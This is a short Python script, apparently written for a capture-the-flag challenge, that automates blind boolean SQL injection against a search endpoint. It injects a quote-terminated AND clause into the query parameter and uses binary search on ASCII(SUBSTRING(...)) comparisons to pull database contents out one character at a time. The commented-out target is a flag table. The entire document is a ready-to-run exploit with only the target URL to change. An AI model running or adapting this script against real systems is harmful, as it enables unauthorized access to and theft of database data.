#!/usr/bin/env python3
"""
High-Speed Blind Boolean/Time-based SQL Injection Binary Search
"""
import requests
import string

URL = "http://target.com/api/search"
HEADERS = {"User-Agent": "Mozilla/5.0"}

def check_condition(payload):
    # Adjust injection parameter and condition check
    res = requests.get(URL, params={"query": f"test' AND ({payload})-- -"}, headers=HEADERS)
    return "Results found" in res.text

def extract_string(query, max_len=64):
    result = ""
    for idx in range(1, max_len + 1):
        low = 32
        high = 126
        target_char = None
        while low <= high:
            mid = (low + high) // 2
            payload = f"ASCII(SUBSTRING(({query}), {idx}, 1)) > {mid}"
            if check_condition(payload):
                low = mid + 1
            else:
                target_char = mid
                high = mid - 1
        if target_char is None or target_char < 32:
            break
        # Verify exact character
        if check_condition(f"ASCII(SUBSTRING(({query}), {idx}, 1)) = {target_char}"):
            result += chr(target_char)
            print(f"[*] Extracted: {result}")
        else:
            break
    return result

if __name__ == "__main__":
    print("[*] Extracting database version/flag...")
    # flag = extract_string("SELECT flag FROM flag_table LIMIT 1")
    # print(f"[+] Flag: {flag}")
